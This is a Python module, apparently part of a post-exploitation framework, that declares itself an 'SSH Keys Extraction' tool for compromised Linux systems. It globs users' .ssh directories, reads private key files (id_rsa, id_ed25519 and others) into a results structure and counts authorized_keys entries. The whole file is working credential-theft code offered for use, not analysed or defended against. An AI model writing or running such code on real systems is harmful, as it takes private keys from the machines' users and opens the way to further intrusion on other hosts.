import os
import glob
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class SSHKeys:
    def __init__(self, logger=None):
        self.name = "SSH Keys Extraction"
        self.description = "Extract SSH private keys and authorized_keys from compromised system"
        self.target_os = "Linux/Unix"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def extract(self, home_dir: str = "/home/*") -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log(f"Extracting SSH keys from {home_dir}", LogLevel.WARNING, indent=1)
            
            ssh_keys = self._extract_ssh_keys(home_dir)
            
            if ssh_keys:
                results["status"] = "successful"
                results["details"]["keys_extracted"] = True
                results["details"]["key_count"] = len(ssh_keys)
                results["details"]["keys"] = ssh_keys
                
                if self.logger:
                    self.logger.log(f"Extracted {len(ssh_keys)} SSH keys/authorized_keys", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "No SSH keys found"
                if self.logger:
                    self.logger.log("No SSH keys found", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _extract_ssh_keys(self, home_dir: str) -> list:
        keys = []
        
        try:
            ssh_dirs = glob.glob(f"{home_dir}/.ssh")
            
            for ssh_dir in ssh_dirs:
                if os.path.isdir(ssh_dir):
                    for key_file in ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519"]:
                        key_path = os.path.join(ssh_dir, key_file)
                        if os.path.exists(key_path):
                            try:
                                with open(key_path, 'r') as f:
                                    key_content = f.read()
                                    keys.append({
                                        "path": key_path,
                                        "type": key_file,
                                        "content": key_content[:100] + "..." if len(key_content) > 100 else key_content
                                    })
                            except:
                                pass
                    
                    auth_keys_path = os.path.join(ssh_dir, "authorized_keys")
                    if os.path.exists(auth_keys_path):
                        try:
                            with open(auth_keys_path, 'r') as f:
                                keys.append({
                                    "path": auth_keys_path,
                                    "type": "authorized_keys",
                                    "entries": len(f.readlines())
                                })
                        except:
                            pass
        except:
            pass
        
        return keys

post_module = SSHKeys()
